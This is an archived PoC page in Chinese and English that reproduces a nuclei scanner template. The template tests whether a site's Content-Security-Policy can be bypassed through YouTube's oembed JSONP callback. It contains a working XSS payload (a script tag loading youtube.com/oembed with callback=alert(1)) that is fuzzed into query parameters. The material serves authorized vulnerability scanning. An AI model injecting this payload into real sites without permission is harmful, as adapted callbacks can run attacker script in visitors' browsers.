---
title: 'youtube-api-csp-bypass: Content-Security-Policy Bypass - YouTube API'
cve: ''
severity: 中危
type: ''
vendor: ''
product: youtube-api-csp-bypass
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/youtube-api-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/5HsqqYB2QBxas8Iz9-Fo6lnqNxdP4_QQjL0Lz800rvkFB6Dv8tknA1JpQ4YQ_n7vUH2UI6fIIb74kR45nRk5BVPJW_q7aie7ISSAIedXeGos74DyJVIagw
references:
- https://infosecwriteups.com/riding-the-waves-of-api-versioning-unmasking-a-stored-xss-vulnerability-bypassing-csp-using-c039c10df2b1
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://ctf.zeyu2001.com/2023/hacktm-ctf-qualifiers/crocodilu
- https://www.youtube.com/oembed?url=http://www.youtube.com/watch?v=bDOYN-6gdRE&format=json&callback=alert(1)
- https://github.com/Mehdi0x90/Web_Hacking/blob/main/CSP%20Bypass.md
- https://projectdiscovery.io/blog/csp-bypass-dast-nuclei-templates-v10-1-5
- https://hurricanelabs.com/blog/bypassing-csp-with-jsonp-endpoints/
- https://www.blackhillsinfosec.com/jsonpeek-and-csp-b-gone/
---

# youtube-api-csp-bypass: Content-Security-Policy Bypass - YouTube API

> 数据来源：[BiuPoC](https://poc.biu.life/ti/5HsqqYB2QBxas8Iz9-Fo6lnqNxdP4_QQjL0Lz800rvkFB6Dv8tknA1JpQ4YQ_n7vUH2UI6fIIb74kR45nRk5BVPJW_q7aie7ISSAIedXeGos74DyJVIagw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：youtube-api-csp-bypass
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: youtube-api-csp-bypass

info:
  name: Content-Security-Policy Bypass - YouTube API
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,youtube-api,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "youtube.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: youtube_api_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://www.youtube.com/oembed?callback=alert(1)"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "youtube_api_csp_xss == true"
# digest: 490a0046304402202a2d3fb31c5c9c2d0f222cb285d1842f443fc4c789b243f8e2e6391bb32e6c46022039d82a5312bf54e3fc51b0fd9c2191caacdfc932a48d9a660abb46acb0ad7daf:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_youtube-api-csp-bypass-content-security-policy-bypass-youtube-api.yaml`](../../pocs/2025/2025_youtube-api-csp-bypass-content-security-policy-bypass-youtube-api.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/youtube-api-csp-bypass.yaml
- https://infosecwriteups.com/riding-the-waves-of-api-versioning-unmasking-a-stored-xss-vulnerability-bypassing-csp-using-c039c10df2b1
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://ctf.zeyu2001.com/2023/hacktm-ctf-qualifiers/crocodilu
- https://www.youtube.com/oembed?url=http://www.youtube.com/watch?v=bDOYN-6gdRE&format=json&callback=alert(1)
- https://github.com/Mehdi0x90/Web_Hacking/blob/main/CSP%20Bypass.md
- https://projectdiscovery.io/blog/csp-bypass-dast-nuclei-templates-v10-1-5
- https://hurricanelabs.com/blog/bypassing-csp-with-jsonp-endpoints/
- https://www.blackhillsinfosec.com/jsonpeek-and-csp-b-gone/
